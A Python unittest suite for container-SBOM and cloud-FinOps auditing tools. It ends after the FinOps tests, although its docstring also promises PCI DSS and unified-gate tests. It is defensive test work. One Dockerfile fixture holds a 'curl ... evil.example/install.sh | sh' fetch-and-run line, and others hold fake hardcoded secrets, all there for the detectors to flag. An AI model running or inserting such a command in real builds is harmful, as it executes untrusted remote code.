#!/usr/bin/env python3
"""
Book174 Comprehensive Zero-Dependency Unit Test Suite (150+ Tests).
Verifies:
  - Pillar 1: container_sbom_auditor.py (SBOM-001..020 positive & negative + CLI)
  - Pillar 2: cloud_finops_auditor.py   (FINOPS-001..020 positive & negative + CLI)
  - Pillar 3: pci_dss_4_0_auditor.py    (PCI4-001..020 positive & negative + CLI)
  - Unified Gate: sbom_finops_pcidss_gate_cli.py (SFP-X01..X05, SARIF 2.1.0, SHA-256, exit codes)

Run with zero bytecode pollution:
  PYTHONDONTWRITEBYTECODE=1 python3 -B -m unittest -v test_sbom_finops_pcidss_suite.py
"""

from __future__ import annotations

import io
import json
import sys
import tempfile
import unittest
from contextlib import redirect_stderr, redirect_stdout
from datetime import datetime, timedelta, timezone
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

import cloud_finops_auditor as finops_mod
import container_sbom_auditor as sbom_mod
import pci_dss_4_0_auditor as pci_mod
import sbom_finops_pcidss_gate_cli as gate_mod

VALID_SHA256 = "a" * 64
FRESH_TS = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
STALE_TS = (datetime.now(timezone.utc) - timedelta(days=45)).strftime("%Y-%m-%dT%H:%M:%SZ")


def _write_temp(tmpdir: Path, rel: str, content: str) -> Path:
    p = tmpdir / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(content, encoding="utf-8")
    return p


def _rule_ids(findings: list) -> set[str]:
    return {f.rule_id for f in findings}


class TestContainerSBOMAuditor(unittest.TestCase):
    """Pillar 1: LS-94 ContainerImageSBOMGuard Pro / tool_189 (SBOM-001..SBOM-020)."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def _hardened_dockerfile(self) -> str:
        return (
            f"FROM cgr.dev/chainguard/go:1.22@sha256:{VALID_SHA256} AS builder\n"
            "WORKDIR /src\n"
            "COPY . .\n"
            "RUN go build -o /out/app ./cmd/app\n\n"
            f"FROM gcr.io/distroless/static-debian12:nonroot@sha256:{VALID_SHA256}\n"
            'LABEL org.opencontainers.image.source="https://github.com/laabe-studio/payments"\n'
            'LABEL org.opencontainers.image.revision="f9c12ab345"\n'
            "COPY --from=builder /out/app /app\n"
            "USER 65532:65532\n"
            "HEALTHCHECK CMD [\"/app\", \"--health\"]\n"
            "ENTRYPOINT [\"/app\"]\n"
        )

    def _hardened_cdx_sbom(self) -> dict:
        return {
            "bomFormat": "CycloneDX",
            "specVersion": "1.5",
            "serialNumber": "urn:uuid:11111111-2222-3333-4444-555555555555",
            "metadata": {
                "timestamp": FRESH_TS,
                "component": {"name": "payment-api", "version": "2.4.0"},
            },
            "sbomDiffGateEnabled": True,
            "components": [
                {
                    "name": "openssl",
                    "version": "3.2.1",
                    "purl": "pkg:apk/wolfi/openssl@3.2.1",
                    "hashes": [{"alg": "SHA-256", "content": VALID_SHA256}],
                    "licenses": [{"license": {"id": "Apache-2.0"}}],
                }
            ],
            "vulnerabilities": [],
            "statements": [],
        }

    def test_metadata_contains_all_20_sbom_rules(self) -> None:
        self.assertEqual(len(sbom_mod.RULE_METADATA), 20)
        for i in range(1, 21):
            self.assertIn(f"SBOM-{i:03d}", sbom_mod.RULE_METADATA)

    def test_hardened_dockerfile_zero_findings(self) -> None:
        p = _write_temp(self.root, "Dockerfile", self._hardened_dockerfile())
        self.assertEqual(sbom_mod.audit_file(p), [])

    def test_hardened_cyclonedx_sbom_zero_findings(self) -> None:
        p = _write_temp(self.root, "sbom.cdx.json", json.dumps(self._hardened_cdx_sbom()))
        self.assertEqual(sbom_mod.audit_file(p), [])

    def test_hardened_spdx_sbom_zero_findings(self) -> None:
        doc = {
            "spdxVersion": "SPDX-2.3",
            "documentNamespace": "https://laabe-studio.pages.dev/spdx/pay-1",
            "creationInfo": {"created": FRESH_TS},
            "packages": [
                {
                    "name": "zlib",
                    "licenseConcluded": "Zlib",
                    "externalRefs": [{"referenceType": "purl", "referenceLocator": "pkg:apk/wolfi/zlib@1.3.1"}],
                    "checksums": [{"algorithm": "SHA256", "checksumValue": VALID_SHA256}],
                }
            ],
        }
        p = _write_temp(self.root, "sbom.spdx.json", json.dumps(doc))
        self.assertEqual(sbom_mod.audit_file(p), [])

    def test_sbom_001_unpinned_latest_tag_dockerfile(self) -> None:
        p = _write_temp(self.root, "Dockerfile", "FROM cgr.dev/chainguard/static:latest\nUSER 65532\n")
        self.assertIn("SBOM-001", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_001_unpinned_tag_k8s_yaml(self) -> None:
        p = _write_temp(self.root, "deploy.yaml", "image: cgr.dev/chainguard/static:1.2\n")
        self.assertIn("SBOM-001", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_001_pinned_digest_passes(self) -> None:
        p = _write_temp(self.root, "deploy.yaml", f"image: cgr.dev/chainguard/static:1.2@sha256:{VALID_SHA256}\n")
        self.assertNotIn("SBOM-001", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_002_missing_user_dockerfile(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM gcr.io/distroless/static@sha256:{VALID_SHA256}\n")
        self.assertIn("SBOM-002", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_002_explicit_root_user_dockerfile(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM gcr.io/distroless/static@sha256:{VALID_SHA256}\nUSER root\n")
        self.assertIn("SBOM-002", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_002_k8s_run_as_non_root_false(self) -> None:
        p = _write_temp(self.root, "pod.yaml", "runAsNonRoot: false\n")
        self.assertIn("SBOM-002", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_003_untrusted_registry_detected(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM docker.io/randomuser/app:1.0@sha256:{VALID_SHA256}\n")
        self.assertIn("SBOM-003", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_003_approved_registry_passes(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM cgr.dev/chainguard/static@sha256:{VALID_SHA256}\n")
        self.assertNotIn("SBOM-003", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_004_curl_pipe_sh_detected(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM cgr.dev/chainguard/static@sha256:{VALID_SHA256}\nRUN curl -fsSL https://evil.example/install.sh | sh\n")
        self.assertIn("SBOM-004", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_004_remote_add_url_detected(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM cgr.dev/chainguard/static@sha256:{VALID_SHA256}\nADD https://example.com/bin.tar.gz /tmp/\n")
        self.assertIn("SBOM-004", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_005_hardcoded_secret_dockerfile(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM cgr.dev/chainguard/static@sha256:{VALID_SHA256}\nENV AWS_SECRET_ACCESS_KEY=SuperSecretValue123456\n")
        self.assertIn("SBOM-005", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_005_hardcoded_secret_json(self) -> None:
        p = _write_temp(self.root, "oci.json", json.dumps({"env": ["STRIPE_SECRET=" + "sk_live_" + "1234567890abcdef12"]}))
        self.assertIn("SBOM-005", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_006_bloated_ubuntu_final_stage(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM ubuntu:24.04@sha256:{VALID_SHA256}\nUSER 1000\n")
        self.assertIn("SBOM-006", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_006_oci_interactive_shell_flag(self) -> None:
        p = _write_temp(self.root, "oci.json", json.dumps({"hasInteractiveShell": True}))
        self.assertIn("SBOM-006", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_007_unsigned_cosign_detected(self) -> None:
        p = _write_temp(self.root, "att.json", json.dumps({"cosign": {"keylessVerified": False, "oidcIssuer": ""}}))
        self.assertIn("SBOM-007", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_007_verified_signature_passes(self) -> None:
        p = _write_temp(self.root, "att.json", json.dumps({"signature": {"verified": True, "rekorLogId": "abc123"}}))
        self.assertNotIn("SBOM-007", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_008_incomplete_slsa_provenance(self) -> None:
        doc = {"predicateType": "https://slsa.dev/provenance/v0.2", "predicate": {}}
        p = _write_temp(self.root, "prov.json", json.dumps(doc))
        self.assertIn("SBOM-008", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_008_valid_slsa_v1_provenance_passes(self) -> None:
        doc = {
            "predicateType": "https://slsa.dev/provenance/v1",
            "predicate": {
                "buildDefinition": {
                    "buildType": "https://slsa-framework.github.io/github-actions-buildtypes/workflow/v1",
                    "resolvedDependencies": [{"uri": "git+https://github.com/laabe-studio/pay@refs/heads/main"}],
                },
                "runDetails": {"builder": {"id": "https://github.com/slsa-framework/slsa-github-generator"}},
            },
        }
        p = _write_temp(self.root, "prov.json", json.dumps(doc))
        self.assertNotIn("SBOM-008", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_009_legacy_cyclonedx_1_3_fails(self) -> None:
        doc = self._hardened_cdx_sbom()
        doc["specVersion"] = "1.3"
        p = _write_temp(self.root, "old.cdx.json", json.dumps(doc))
        self.assertIn("SBOM-009", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_009_legacy_spdx_2_1_fails(self) -> None:
        doc = {"spdxVersion": "SPDX-2.1", "packages": []}
        p = _write_temp(self.root, "old.spdx.json", json.dumps(doc))
        self.assertIn("SBOM-009", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_010_missing_purl_and_hash(self) -> None:
        doc = self._hardened_cdx_sbom()
        doc["components"] = [{"name": "libfoo", "licenses": [{"license": {"id": "MIT"}}]}]
        p = _write_temp(self.root, "nopurl.json", json.dumps(doc))
        self.assertIn("SBOM-010", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_011_unmitigated_critical_cve_detected(self) -> None:
        doc = self._hardened_cdx_sbom()
        doc["vulnerabilities"] = [{"id": "CVE-2025-9999", "severity": "CRITICAL", "kev": True}]
        p = _write_temp(self.root, "vuln.json", json.dumps(doc))
        self.assertIn("SBOM-011", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_011_mitigated_with_valid_openvex_passes(self) -> None:
        doc = self._hardened_cdx_sbom()
        doc["vulnerabilities"] = [{"id": "CVE-2025-9999", "severity": "CRITICAL", "kev": True}]
        doc["statements"] = [
            {
                "vulnerability": {"name": "CVE-2025-9999"},
                "status": "not_affected",
                "justification": "vulnerable_code_not_in_execute_path",
                "impact_statement": "Vulnerable TLS renegotiation symbol is compiled out.",
            }
        ]
        p = _write_temp(self.root, "vex_ok.json", json.dumps(doc))
        ids = _rule_ids(sbom_mod.audit_file(p))
        self.assertNotIn("SBOM-011", ids)
        self.assertNotIn("SBOM-012", ids)

    def test_sbom_012_invalid_openvex_justification_detected(self) -> None:
        doc = self._hardened_cdx_sbom()
        doc["statements"] = [
            {"vulnerability": {"name": "CVE-2025-1111"}, "status": "not_affected", "justification": "trust_me", "impact_statement": ""}
        ]
        p = _write_temp(self.root, "vex_bad.json", json.dumps(doc))
        self.assertIn("SBOM-012", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_013_prohibited_agpl_license_detected(self) -> None:
        doc = self._hardened_cdx_sbom()
        doc["components"][0]["licenses"] = [{"license": {"id": "AGPL-3.0-only"}}]
        p = _write_temp(self.root, "lic.json", json.dumps(doc))
        self.assertIn("SBOM-013", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_013_spdx_noassertion_license_detected(self) -> None:
        doc = {
            "spdxVersion": "SPDX-2.3",
            "documentNamespace": "https://example.org/spdx",
            "packages": [
                {
                    "name": "mystery-pkg",
                    "licenseConcluded": "NOASSERTION",
                    "externalRefs": [{"referenceType": "purl", "referenceLocator": "pkg:pypi/mystery@1.0"}],
                    "checksums": [{"algorithm": "SHA256", "checksumValue": VALID_SHA256}],
                }
            ],
        }
        p = _write_temp(self.root, "spdx_lic.json", json.dumps(doc))
        self.assertIn("SBOM-013", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_014_unpinned_apt_install_detected(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM cgr.dev/chainguard/static@sha256:{VALID_SHA256}\nRUN apt-get install -y curl\n")
        self.assertIn("SBOM-014", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_014_unpinned_pip_install_detected(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM cgr.dev/chainguard/static@sha256:{VALID_SHA256}\nRUN pip install requests\n")
        self.assertIn("SBOM-014", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_014_pinned_pip_require_hashes_passes(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM cgr.dev/chainguard/static@sha256:{VALID_SHA256}\nRUN pip install --require-hashes -r requirements.txt\n")
        self.assertNotIn("SBOM-014", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_015_suid_chmod_dockerfile(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM cgr.dev/chainguard/static@sha256:{VALID_SHA256}\nRUN chmod u+s /usr/local/bin/helper\n")
        self.assertIn("SBOM-015", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_015_suid_binaries_json(self) -> None:
        p = _write_temp(self.root, "scan.json", json.dumps({"suidBinaries": ["/usr/bin/passwd"]}))
        self.assertIn("SBOM-015", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_016_compiler_in_final_stage_dockerfile(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM cgr.dev/chainguard/static@sha256:{VALID_SHA256}\nRUN apk add gcc=13.2.1\n")
        self.assertIn("SBOM-016", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_016_compiler_in_installed_packages_json(self) -> None:
        p = _write_temp(self.root, "oci.json", json.dumps({"installedPackages": ["gcc", "openssl"]}))
        self.assertIn("SBOM-016", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_017_missing_oci_annotations_dockerfile(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM gcr.io/distroless/static@sha256:{VALID_SHA256}\nUSER 65532\n")
        self.assertIn("SBOM-017", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_017_missing_oci_annotations_json(self) -> None:
        p = _write_temp(self.root, "oci.json", json.dumps({"annotations": {"org.opencontainers.image.title": "pay"}}))
        self.assertIn("SBOM-017", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_018_missing_healthcheck_dockerfile(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM gcr.io/distroless/static@sha256:{VALID_SHA256}\nUSER 65532\n")
        self.assertIn("SBOM-018", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_018_writable_rootfs_json(self) -> None:
        p = _write_temp(self.root, "oci.json", json.dumps({"readOnlyRootFilesystem": False}))
        self.assertIn("SBOM-018", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_019_eol_base_image_detected(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM cgr.dev/chainguard/python:3.8@sha256:{VALID_SHA256}\n")
        self.assertIn("SBOM-019", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_019_eol_alpine_3_14_detected(self) -> None:
        p = _write_temp(self.root, "oci.json", json.dumps({"baseImage": f"registry.internal/alpine:3.14@sha256:{VALID_SHA256}"}))
        self.assertIn("SBOM-019", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_020_stale_sbom_timestamp_detected(self) -> None:
        doc = self._hardened_cdx_sbom()
        doc["metadata"]["timestamp"] = STALE_TS
        p = _write_temp(self.root, "stale.json", json.dumps(doc))
        self.assertIn("SBOM-020", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_020_disabled_diff_gate_detected(self) -> None:
        doc = self._hardened_cdx_sbom()
        doc["sbomDiffGateEnabled"] = False
        p = _write_temp(self.root, "nodiff.json", json.dumps(doc))
        self.assertIn("SBOM-020", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_cli_pass_fail_and_missing_path(self) -> None:
        good = _write_temp(self.root, "good/Dockerfile", self._hardened_dockerfile())
        bad = _write_temp(self.root, "bad/Dockerfile", "FROM ubuntu:18.04\n")
        buf = io.StringIO()
        with redirect_stdout(buf):
            rc_good = sbom_mod.main([str(good), "--format", "json"])
        self.assertEqual(rc_good, 0)
        self.assertTrue(json.loads(buf.getvalue())["gate_passed"])

        buf2 = io.StringIO()
        with redirect_stdout(buf2):
            rc_bad = sbom_mod.main([str(bad), "--fail-on", "HIGH"])
        self.assertEqual(rc_bad, 1)

        err = io.StringIO()
        with redirect_stderr(err):
            rc_missing = sbom_mod.main([str(self.root / "nope")])
        self.assertEqual(rc_missing, 2)


class TestCloudFinOpsAuditor(unittest.TestCase):
    """Pillar 2: LS-95 CloudFinOpsWasteGuard Pro / tool_190 (FINOPS-001..FINOPS-020)."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def _hardened_finops_snapshot(self) -> dict:
        return {
            "tags": {"cost_center": "CC-4100", "owner": "payments-sre", "environment": "prod", "service": "checkout"},
            "focusRecords": [
                {
                    "BillingAccountId": "111122223333",
                    "BilledCost": 142.50,
                    "EffectiveCost": 118.20,
                    "ChargeCategory": "Usage",
                    "ResourceId": "i-0a1b2c3d4e5f",
                    "PricingCategory": "Committed",
                }
            ],
            "instances": [
                {
                    "id": "i-gpu-train-01",
                    "instanceType": "p4d.24xlarge",
                    "gpuCount": 8,
                    "gpuUtilizationPct": 78.5,
                    "cpuUtilizationPct": 62.0,
                    "networkMBPerDay": 4500.0,
                    "idleDays": 0,
                    "environment": "prod",
                    "offHoursSchedule": "n/a",
                    "workloadClass": "stateful-ml",
                    "pricingModel": "committed",
                }
            ],
            "volumes": [{"id": "vol-001", "state": "in-use", "attached": True, "volumeType": "gp3", "sizeGiB": 200}],
            "publicIps": [{"id": "eip-001", "associated": True, "associationId": "eipassoc-123"}],
            "natGateways": [{"id": "nat-001", "bytesOut7d": 500000000, "s3GatewayEndpointConfigured": True}],
            "k8sWorkloads": [
                {
                    "name": "checkout-api",
                    "cpuRequestMillicores": 500,
                    "cpuP95Millicores": 380,
                    "memoryRequestMiB": 512,
                    "memoryP95MiB": 400,
                    "hasLimits": True,
                    "hpaEnabled": True,
                    "vpaEnabled": True,
                    "karpenterConsolidation": True,
                }
            ],
            "buckets": [{"name": "laabe-audit-archive", "lifecyclePolicyEnabled": True, "lifecycleRules": [{"id": "tier-glacier"}]}],
            "snapshots": [{"id": "snap-001", "ageDays": 14, "legalHold": False}],
            "networkTransfer": {"crossAzGBPerMonth": 420.0, "topologyAwareRoutingEnabled": True},
            "logGroups": [{"name": "/prod/checkout", "retentionDays": 90, "logLevel": "INFO", "environment": "prod"}],
            "commitments": {"coveragePct": 76.0, "utilizationPct": 93.0},
            "databases": [{"id": "rds-pay-prod", "cpuUtilizationPct": 48.0, "environment": "prod", "multiAz": True}],
            "finopsGovernance": {"budgetAlertsEnabled": True, "anomalyDetectionEnabled": True},
            "loadBalancers": [{"id": "alb-pay-01", "healthyTargets": 6, "requests7d": 12000000}],
        }

    def test_metadata_contains_all_20_finops_rules(self) -> None:
        self.assertEqual(len(finops_mod.RULE_METADATA), 20)
        for i in range(1, 21):
            self.assertIn(f"FINOPS-{i:03d}", finops_mod.RULE_METADATA)

    def test_hardened_finops_snapshot_zero_findings(self) -> None:
        p = _write_temp(self.root, "clean.json", json.dumps(self._hardened_finops_snapshot()))
        self.assertEqual(finops_mod.audit_file(p), [])

    def test_finops_001_missing_tags_top_level(self) -> None:
        p = _write_temp(self.root, "tags.json", json.dumps({"tags": {"environment": "prod"}}))
        self.assertIn("FINOPS-001", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_001_missing_tags_resource_list(self) -> None:
        p = _write_temp(self.root, "res.json", json.dumps({"resources": [{"id": "ec2-99", "tags": {"owner": "ops"}}]}))
        self.assertIn("FINOPS-001", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_002_incomplete_focus_record(self) -> None:
        p = _write_temp(self.root, "focus.json", json.dumps({"focusRecords": [{"BillingAccountId": "123", "BilledCost": 10.0}]}))
        self.assertIn("FINOPS-002", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_002_incomplete_focus_schema_columns(self) -> None:
        p = _write_temp(self.root, "schema.json", json.dumps({"focusSchemaColumns": ["BillingAccountId", "BilledCost"]}))
        self.assertIn("FINOPS-002", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_003_idle_gpu_instance_detected(self) -> None:
        doc = {"instances": [{"id": "gpu-idle", "instanceType": "g5.12xlarge", "gpuCount": 4, "gpuUtilizationPct": 3.2}]}
        p = _write_temp(self.root, "gpu.json", json.dumps(doc))
        self.assertIn("FINOPS-003", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_003_active_gpu_passes(self) -> None:
        doc = {"instances": [{"id": "gpu-busy", "instanceType": "g5.12xlarge", "gpuCount": 4, "gpuUtilizationPct": 82.0}]}
        p = _write_temp(self.root, "gpu_ok.json", json.dumps(doc))
        self.assertNotIn("FINOPS-003", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_004_zombie_compute_detected(self) -> None:
        doc = {"instances": [{"id": "vm-zombie", "instanceType": "m7i.xlarge", "cpuUtilizationPct": 1.2, "networkMBPerDay": 0.4, "idleDays": 14}]}
        p = _write_temp(self.root, "zombie.json", json.dumps(doc))
        self.assertIn("FINOPS-004", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_004_short_idle_window_passes(self) -> None:
        doc = {"instances": [{"id": "vm-brief", "instanceType": "m7i.xlarge", "cpuUtilizationPct": 2.0, "networkMBPerDay": 1.0, "idleDays": 2}]}
        p = _write_temp(self.root, "brief.json", json.dumps(doc))
        self.assertNotIn("FINOPS-004", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_005_orphaned_ebs_volume_detected(self) -> None:
        doc = {"volumes": [{"id": "vol-orphan", "state": "available", "attached": False, "volumeType": "gp3", "sizeGiB": 500}]}
        p = _write_temp(self.root, "vol.json", json.dumps(doc))
        self.assertIn("FINOPS-005", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_006_unassociated_eip_detected(self) -> None:
        doc = {"publicIps": [{"id": "eip-orphan", "associated": False}]}
        p = _write_temp(self.root, "eip.json", json.dumps(doc))
        self.assertIn("FINOPS-006", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_007_idle_nat_gateway_detected(self) -> None:
        doc = {"natGateways": [{"id": "nat-idle", "bytesOut7d": 0, "s3GatewayEndpointConfigured": True}]}
        p = _write_temp(self.root, "nat.json", json.dumps(doc))
        self.assertIn("FINOPS-007", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_007_missing_s3_gateway_endpoint_detected(self) -> None:
        doc = {"natGateways": [{"id": "nat-novpce", "bytesOut7d": 100000, "s3GatewayEndpointConfigured": False}]}
        p = _write_temp(self.root, "nat2.json", json.dumps(doc))
        self.assertIn("FINOPS-007", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_008_overprovisioned_k8s_requests(self) -> None:
        doc = {"k8sWorkloads": [{"name": "fat-pod", "cpuRequestMillicores": 4000, "cpuP95Millicores": 400, "memoryRequestMiB": 4096, "memoryP95MiB": 1000, "hasLimits": True}]}
        p = _write_temp(self.root, "k8s.json", json.dumps(doc))
        self.assertIn("FINOPS-008", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_008_missing_resources_k8s_yaml(self) -> None:
        p = _write_temp(self.root, "deploy.yaml", "kind: Deployment\nmetadata:\n  name: app\n")
        self.assertIn("FINOPS-008", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_009_no_autoscaling_detected(self) -> None:
        doc = {"k8sWorkloads": [{"name": "static-svc", "cpuRequestMillicores": 500, "cpuP95Millicores": 300, "memoryRequestMiB": 512, "memoryP95MiB": 350, "hasLimits": True, "hpaEnabled": False, "vpaEnabled": False, "karpenterConsolidation": False}]}
        p = _write_temp(self.root, "scale.json", json.dumps(doc))
        self.assertIn("FINOPS-009", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_010_legacy_gp2_volume_json(self) -> None:
        doc = {"volumes": [{"id": "vol-gp2", "state": "in-use", "attached": True, "volumeType": "gp2"}]}
        p = _write_temp(self.root, "gp2.json", json.dumps(doc))
        self.assertIn("FINOPS-010", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_010_legacy_m4_instance_terraform(self) -> None:
        p = _write_temp(self.root, "main.tf", 'resource "aws_instance" "old" {\n  instance_type = "m4.2xlarge"\n}\n')
        self.assertIn("FINOPS-010", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_010_legacy_gp2_terraform(self) -> None:
        p = _write_temp(self.root, "ebs.tf", 'resource "aws_ebs_volume" "v" {\n  type = "gp2"\n}\n')
        self.assertIn("FINOPS-010", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_011_bucket_missing_lifecycle_json(self) -> None:
        doc = {"buckets": [{"name": "raw-dumps", "lifecyclePolicyEnabled": False}]}
        p = _write_temp(self.root, "s3.json", json.dumps(doc))
        self.assertIn("FINOPS-011", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_011_bucket_missing_lifecycle_terraform(self) -> None:
        p = _write_temp(self.root, "s3.tf", 'resource "aws_s3_bucket" "raw" {\n  bucket = "raw-data"\n}\n')
        self.assertIn("FINOPS-011", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_012_stale_snapshot_over_90d(self) -> None:
        doc = {"snapshots": [{"id": "snap-old", "ageDays": 180, "legalHold": False}]}
        p = _write_temp(self.root, "snap.json", json.dumps(doc))
        self.assertIn("FINOPS-012", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_012_legal_hold_snapshot_exempt(self) -> None:
        doc = {"snapshots": [{"id": "snap-legal", "ageDays": 365, "legalHold": True}]}
        p = _write_temp(self.root, "snap_ok.json", json.dumps(doc))
        self.assertNotIn("FINOPS-012", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_013_cross_az_egress_detected(self) -> None:
        doc = {"networkTransfer": {"crossAzGBPerMonth": 18500.0, "topologyAwareRoutingEnabled": False}}
        p = _write_temp(self.root, "net.json", json.dumps(doc))
        self.assertIn("FINOPS-013", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_013_topology_hints_disabled_yaml(self) -> None:
        p = _write_temp(self.root, "svc.yaml", "topologyAwareHints: Disabled\n")
        self.assertIn("FINOPS-013", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_014_infinite_log_retention_json(self) -> None:
        doc = {"logGroups": [{"name": "/prod/noisy", "retentionDays": 0, "logLevel": "DEBUG", "environment": "prod"}]}
        p = _write_temp(self.root, "logs.json", json.dumps(doc))
        self.assertIn("FINOPS-014", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_014_infinite_log_retention_terraform(self) -> None:
        p = _write_temp(self.root, "cw.tf", 'resource "aws_cloudwatch_log_group" "g" {\n  retention_in_days = 0\n}\n')
        self.assertIn("FINOPS-014", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_015_nonprod_24x7_instance_detected(self) -> None:
        doc = {"instances": [{"id": "dev-box-1", "instanceType": "m7i.large", "environment": "staging", "offHoursSchedule": "24x7"}]}
        p = _write_temp(self.root, "dev.json", json.dumps(doc))
        self.assertIn("FINOPS-015", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_015_nonprod_scheduled_passes(self) -> None:
        doc = {"instances": [{"id": "dev-box-2", "instanceType": "m7i.large", "environment": "staging", "offHoursSchedule": "Mon-Fri 08:00-19:00 UTC"}]}
        p = _write_temp(self.root, "dev_ok.json", json.dumps(doc))
        self.assertNotIn("FINOPS-015", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_016_low_savings_plan_coverage(self) -> None:
        doc = {"commitments": {"coveragePct": 32.0, "utilizationPct": 95.0}}
        p = _write_temp(self.root, "sp.json", json.dumps(doc))
        self.assertIn("FINOPS-016", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_016_low_cud_utilization(self) -> None:
        doc = {"commitments": {"coveragePct": 75.0, "utilizationPct": 61.0}}
        p = _write_temp(self.root, "cud.json", json.dumps(doc))
        self.assertIn("FINOPS-016", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_017_underutilized_rds_detected(self) -> None:
        doc = {"databases": [{"id": "rds-idle", "cpuUtilizationPct": 4.5, "environment": "prod", "multiAz": True}]}
        p = _write_temp(self.root, "db.json", json.dumps(doc))
        self.assertIn("FINOPS-017", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_017_nonprod_multi_az_terraform(self) -> None:
        p = _write_temp(self.root, "rds_dev.tf", 'resource "aws_db_instance" "dev" {\n  multi_az = true\n}\n')
        self.assertIn("FINOPS-017", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_018_missing_budget_and_anomaly_alerts(self) -> None:
        doc = {"finopsGovernance": {"budgetAlertsEnabled": False, "anomalyDetectionEnabled": False}}
        p = _write_temp(self.root, "gov.json", json.dumps(doc))
        self.assertIn("FINOPS-018", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_019_abandoned_load_balancer_detected(self) -> None:
        doc = {"loadBalancers": [{"id": "alb-ghost", "healthyTargets": 0, "requests7d": 0}]}
        p = _write_temp(self.root, "alb.json", json.dumps(doc))
        self.assertIn("FINOPS-019", _rule_ids(finops_mod.audit_file(p)))

